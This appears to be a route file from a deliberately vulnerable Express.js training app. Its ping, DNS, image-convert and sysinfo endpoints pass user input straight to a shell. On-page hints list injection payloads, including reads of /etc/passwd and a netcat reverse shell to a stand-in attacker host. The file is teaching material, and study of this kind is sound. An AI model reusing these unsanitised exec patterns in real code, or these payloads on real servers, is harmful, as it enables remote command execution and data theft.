const express = require('express');
const router = express.Router();
const { exec } = require('child_process');
const util = require('util');
const execPromise = util.promisify(exec);

// ⚠️ COMMAND INJECTION - Ping utility ⚠️
router.get('/ping', (req, res) => {
  const host = req.query.host;

  if (!host) {
    return res.send(`
      <!DOCTYPE html>
      <html>
      <head>
        <title>Command Injection - Ping</title>
        <style>
          body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
          .warning { background: #ff0000; color: white; padding: 10px; margin-bottom: 20px; }
          .hint { background: #fff3cd; padding: 10px; margin: 10px 0; font-size: 12px; }
          input { width: 70%; padding: 10px; }
          button { padding: 10px 20px; background: #007bff; color: white; border: none; cursor: pointer; }
        </style>
      </head>
      <body>
        <div class="warning">⚠️ VULNERABLE TO COMMAND INJECTION</div>
        <h2>Ping Utility</h2>
        <p>Enter a hostname or IP address to ping:</p>

        <form method="GET" action="/cmd/ping">
          <input type="text" name="host" placeholder="example.com or 8.8.8.8" required>
          <button type="submit">Ping</button>
        </form>

        <div class="hint">
          <strong>Command Injection Attack Examples:</strong><br><br>
          Try: <code>127.0.0.1; ls -la</code><br>
          Try: <code>127.0.0.1 && whoami</code><br>
          Try: <code>127.0.0.1 | cat /etc/passwd</code><br>
          Try: <code>127.0.0.1; cat package.json</code><br>
          Try: <code>$(whoami)</code><br>
          Try: <code>\`id\`</code><br>
          Try: <code>127.0.0.1; nc -e /bin/sh attacker.com 4444</code> (reverse shell)
        </div>

        <p><a href="/">← Back to home</a></p>
      </body>
      </html>
    `);
  }

  // ⚠️ VULNERABILITY: Direct command execution with user input! ⚠️
  const command = `ping -c 4 ${host}`;

  console.log('🔴 COMMAND INJECTION: Executing:', command);

  exec(command, { timeout: 10000 }, (error, stdout, stderr) => {
    res.send(`
      <!DOCTYPE html>
      <html>
      <head>
        <title>Ping Result</title>
        <style>
          body { font-family: Arial, sans-serif; max-width: 900px; margin: 50px auto; padding: 20px; }
          .info { background: #e7f3ff; padding: 15px; margin: 20px 0; }
          pre { background: #1e1e1e; color: #00ff00; padding: 15px; overflow-x: auto; max-height: 500px; overflow-y: auto; }
          .error { background: #ffebee; color: #c62828; padding: 15px; }
        </style>
      </head>
      <body>
        <h2>Ping Result</h2>
        <div class="info">
          <strong>Host:</strong> ${host}<br>
          <strong>Command executed:</strong> <code>${command}</code>
        </div>

        <h3>Output:</h3>
        <pre>${stdout || '(no output)'}</pre>

        ${stderr ? `<h3>Errors:</h3><pre class="error">${stderr}</pre>` : ''}
        ${error ? `<h3>Error:</h3><pre class="error">${error.message}</pre>` : ''}

        <div style="background: #fff3cd; padding: 10px; margin: 20px 0;">
          ⚠️ This command was executed without any input validation!<br>
          An attacker can execute arbitrary commands on the server.
        </div>

        <p><a href="/cmd/ping">Ping another host</a> | <a href="/">Home</a></p>
      </body>
      </html>
    `);
  });
});

// ⚠️ COMMAND INJECTION - DNS lookup ⚠️
router.get('/dns', (req, res) => {
  const domain = req.query.domain;

  if (!domain) {
    return res.send(`
      <!DOCTYPE html>
      <html>
      <head>
        <title>Command Injection - DNS Lookup</title>
        <style>
          body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
          .warning { background: #ff0000; color: white; padding: 10px; margin-bottom: 20px; }
          .hint { background: #fff3cd; padding: 10px; margin: 10px 0; font-size: 12px; }
          input { width: 70%; padding: 10px; }
          button { padding: 10px 20px; background: #007bff; color: white; border: none; cursor: pointer; }
        </style>
      </head>
      <body>
        <div class="warning">⚠️ VULNERABLE TO COMMAND INJECTION</div>
        <h2>DNS Lookup Tool</h2>
        <p>Enter a domain name to lookup:</p>

        <form method="GET" action="/cmd/dns">
          <input type="text" name="domain" placeholder="example.com" required>
          <button type="submit">Lookup</button>
        </form>

        <div class="hint">
          <strong>Command Injection Examples:</strong><br>
          Try: <code>example.com; ls</code><br>
          Try: <code>example.com && cat /etc/hosts</code><br>
          Try: <code>example.com; pwd</code><br>
          Try: <code>example.com | whoami</code>
        </div>

        <p><a href="/">← Back to home</a></p>
      </body>
      </html>
    `);
  }

  // ⚠️ VULNERABILITY: Direct command execution! ⚠️
  const command = `nslookup ${domain}`;

  console.log('🔴 COMMAND INJECTION: Executing:', command);

  exec(command, { timeout: 10000 }, (error, stdout, stderr) => {
    res.send(`
      <!DOCTYPE html>
      <html>
      <head>
        <title>DNS Lookup Result</title>
        <style>
          body { font-family: Arial, sans-serif; max-width: 900px; margin: 50px auto; padding: 20px; }
          .info { background: #e7f3ff; padding: 15px; margin: 20px 0; }
          pre { background: #1e1e1e; color: #00ff00; padding: 15px; overflow-x: auto; }
        </style>
      </head>
      <body>
        <h2>DNS Lookup Result</h2>
        <div class="info">
          <strong>Domain:</strong> ${domain}<br>
          <strong>Command:</strong> <code>${command}</code>
        </div>

        <h3>Output:</h3>
        <pre>${stdout || '(no output)'}</pre>

        ${stderr ? `<h3>Stderr:</h3><pre>${stderr}</pre>` : ''}
        ${error ? `<h3>Error:</h3><pre>${error.message}</pre>` : ''}

        <p><a href="/cmd/dns">Another lookup</a> | <a href="/">Home</a></p>
      </body>
      </html>
    `);
  });
});

// ⚠️ COMMAND INJECTION - Image conversion ⚠️
router.get('/convert', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>Command Injection - Image Convert</title>
      <style>
        body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
        .warning { background: #ff0000; color: white; padding: 10px; margin-bottom: 20px; }
        .hint { background: #fff3cd; padding: 10px; margin: 10px 0; font-size: 12px; }
        input, select, button { width: 100%; padding: 10px; margin: 10px 0; }
        button { background: #007bff; color: white; border: none; cursor: pointer; }
      </style>
    </head>
    <body>
      <div class="warning">⚠️ VULNERABLE TO COMMAND INJECTION</div>
      <h2>Image Converter</h2>
      <p>Convert image to different format:</p>

      <form method="POST" action="/cmd/convert">
        <label>Input filename:</label>
        <input type="text" name="input" placeholder="image.jpg" required>

        <label>Output filename:</label>
        <input type="text" name="output" placeholder="image.png" required>

        <label>Format:</label>
        <select name="format">
          <option value="png">PNG</option>
          <option value="jpg">JPG</option>
          <option value="gif">GIF</option>
        </select>

        <button type="submit">Convert</button>
      </form>

      <div class="hint">
        <strong>Command Injection Examples:</strong><br>
        Input: <code>image.jpg; cat /etc/passwd > output.txt</code><br>
        Output: <code>output.png</code><br><br>
        Or inject in output field:<br>
        Output: <code>out.png; whoami > hacked.txt</code>
      </div>

      <p><a href="/">← Back to home</a></p>
    </body>
    </html>
  `);
});

router.post('/convert', (req, res) => {
  const { input, output, format } = req.body;

  // ⚠️ VULNERABILITY: Direct command execution with user input! ⚠️
  // This simulates using ImageMagick's convert command
  const command = `echo "Simulating: convert ${input} -format ${format} ${output}"`;

  console.log('🔴 COMMAND INJECTION: Executing:', command);

  exec(command, { timeout: 10000 }, (error, stdout, stderr) => {
    res.send(`
      <!DOCTYPE html>
      <html>
      <head>
        <title>Conversion Result</title>
        <style>
          body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
          .info { background: #e7f3ff; padding: 15px; margin: 20px 0; }
          pre { background: #1e1e1e; color: #00ff00; padding: 15px; overflow-x: auto; }
        </style>
      </head>
      <body>
        <h2>Image Conversion</h2>
        <div class="info">
          <strong>Input:</strong> ${input}<br>
          <strong>Output:</strong> ${output}<br>
          <strong>Format:</strong> ${format}<br>
          <strong>Command:</strong> <code>${command}</code>
        </div>

        <h3>Result:</h3>
        <pre>${stdout}</pre>

        ${stderr ? `<pre>${stderr}</pre>` : ''}
        ${error ? `<pre>${error.message}</pre>` : ''}

        <div style="background: #fff3cd; padding: 10px; margin: 20px 0;">
          ⚠️ This demonstrates command injection in file processing utilities!<br>
          Real apps using ImageMagick, FFmpeg, etc. can be vulnerable if not properly sanitized.
        </div>

        <p><a href="/cmd/convert">Convert another</a> | <a href="/">Home</a></p>
      </body>
      </html>
    `);
  });
});

// ⚠️ COMMAND INJECTION - System info ⚠️
router.get('/sysinfo', (req, res) => {
  const cmd = req.query.cmd || 'uname -a';

  // ⚠️ SUPER VULNERABLE: Letting user specify the entire command! ⚠️
  console.log('🔴 COMMAND INJECTION: Executing user command:', cmd);

  exec(cmd, { timeout: 10000 }, (error, stdout, stderr) => {
    res.send(`
      <!DOCTYPE html>
      <html>
      <head>
        <title>Command Injection - System Info</title>
        <style>
          body { font-family: Arial, sans-serif; max-width: 900px; margin: 50px auto; padding: 20px; }
          .warning { background: #ff0000; color: white; padding: 10px; margin-bottom: 20px; }
          .hint { background: #fff3cd; padding: 10px; margin: 10px 0; font-size: 12px; }
          pre { background: #1e1e1e; color: #00ff00; padding: 15px; overflow-x: auto; }
          input { width: 70%; padding: 10px; }
          button { padding: 10px 20px; background: #007bff; color: white; border: none; cursor: pointer; }
        </style>
      </head>
      <body>
        <div class="warning">⚠️ EXTREMELY VULNERABLE - Direct Command Execution!</div>
        <h2>System Information</h2>

        <form method="GET" action="/cmd/sysinfo">
          <input type="text" name="cmd" value="${cmd}" placeholder="Enter command">
          <button type="submit">Execute</button>
        </form>

        <div class="hint">
          <strong>Try these commands:</strong><br>
          <code>ls -la</code> | <code>whoami</code> | <code>pwd</code> | <code>cat /etc/passwd</code> | <code>env</code>
        </div>

        <h3>Command Output:</h3>
        <pre>${stdout || '(no output)'}</pre>

        ${stderr ? `<h3>Errors:</h3><pre style="background: #3d1e1e; color: #ff6b6b;">${stderr}</pre>` : ''}
        ${error ? `<h3>Error:</h3><pre style="background: #3d1e1e; color: #ff6b6b;">${error.message}</pre>` : ''}

        <div style="background: #ff0000; color: white; padding: 15px; margin: 20px 0; font-weight: bold;">
          🚨 CRITICAL: This endpoint allows executing ANY system command!<br>
          This is the most dangerous type of command injection vulnerability.
        </div>

        <p><a href="/">← Back to home</a></p>
      </body>
      </html>
    `);
  });
});

module.exports = router;
